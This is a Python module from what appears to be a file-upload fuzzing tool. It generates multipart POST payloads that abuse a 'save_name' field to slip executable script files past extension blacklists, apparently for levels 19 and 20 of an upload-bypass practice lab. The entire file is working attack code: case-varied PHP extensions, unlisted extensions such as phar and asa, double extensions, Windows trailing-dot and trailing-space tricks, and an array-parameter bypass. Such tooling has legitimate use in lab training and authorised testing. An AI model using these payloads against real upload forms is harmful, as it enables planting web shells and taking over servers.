# -*- coding: utf-8 -*-
"""save_name POST 参数绕过策略 - 针对 Pass-19/20"""

import re
from .base import FuzzStrategy
from ..utils.helpers import extract_filename_parts
from ..utils.constants import BACKEND_LANGUAGES


class SaveNameBypassStrategy(FuzzStrategy):
    name = "save_name"
    description = "save_name POST parameter bypass for Pass-19/20"
    category = "save_name"

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        # 提取 boundary
        boundary_match = re.search(r'--([\w-]+)', template)
        if not boundary_match:
            return
        boundary = boundary_match.group(1)

        # 提取文件部分内容
        file_section = self._extract_file_section(template, boundary)

        bypass_names = self._generate_bypass_names(base_name)

        for bypass_name in bypass_names:
            # 构建包含 file + save_name 的完整 payload
            new_payload = '--{b}\r\n'.format(b=boundary)
            new_payload += file_section.rstrip('\r\n') + '\r\n'
            new_payload += '--{b}\r\n'.format(b=boundary)
            new_payload += 'Content-Disposition: form-data; name="save_name"\r\n\r\n'
            new_payload += '{name}\r\n'.format(name=bypass_name)
            new_payload += '--{b}--\r\n'.format(b=boundary)

            yield new_payload

    def _extract_file_section(self, template, boundary):
        """提取文件上传部分（第一个 --boundary 之后，最后一个 --boundary-- 之前）"""
        # 找到第一个 --boundary\n
        start_marker = '--' + boundary + '\n'
        start_idx = template.find(start_marker)
        if start_idx == -1:
            start_marker = '--' + boundary + '\r\n'
            start_idx = template.find(start_marker)
        if start_idx == -1:
            return ''
        start_idx += len(start_marker)

        # 找到最后一个 --boundary--
        end_marker = '--' + boundary + '--'
        end_idx = template.rfind(end_marker)
        if end_idx == -1:
            return ''

        section = template[start_idx:end_idx]
        # 去掉开头的空行
        return section.lstrip('\n').lstrip('\r')

    def _generate_bypass_names(self, base_name):
        names = []

        # === Pass-19: 黑名单绕过 (大小写 + 未列入扩展名) ===
        for ext in BACKEND_LANGUAGES.get('php', []):
            for var in self._case_variations(ext):
                names.append('{}.{}'.format(base_name, var))

        # 未列入 Pass-19 黑名单的扩展名
        for ext in ['phar', 'asa', 'cer', 'cdx', 'htr', 'ashx', 'asmx']:
            names.append('{}.{}'.format(base_name, ext))

        # 双扩展名
        for lang in ['php', 'asp', 'jsp']:
            for ext in BACKEND_LANGUAGES.get(lang, [])[:3]:
                names.append('{}.{}.jpg'.format(base_name, ext))
                names.append('{}.{}.png'.format(base_name, ext))

        # Windows 环境
        for ext in ['php', 'php3', 'phtml']:
            names.append('{}.{}.'.format(base_name, ext))
            names.append('{}.{} '.format(base_name, ext))

        # === Pass-20: 数组传参绕过 ===
        for ext in BACKEND_LANGUAGES.get('php', [])[:3]:
            names.append('{}[0].{}'.format(base_name, ext))
            names.append('{}[2].{}'.format(base_name, 'jpg'))

        # 去重
        seen = set()
        unique = []
        for n in names:
            if n not in seen:
                seen.add(n)
                unique.append(n)
        return unique

    def _case_variations(self, ext):
        if len(ext) > 5:
            return [ext.upper(), ext.capitalize()]
        variations = set()
        variations.add(ext.upper())
        variations.add(ext.lower())
        variations.add(ext.capitalize())
        if len(ext) >= 2:
            variations.add(ext[0].upper() + ext[1:].lower())
            variations.add(ext[0].lower() + ext[1:].upper())
        if len(ext) >= 3:
            alt1 = ''.join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(ext))
            alt2 = ''.join(c.lower() if i % 2 == 0 else c.upper() for i, c in enumerate(ext))
            variations.add(alt1)
            variations.add(alt2)
        return list(variations)
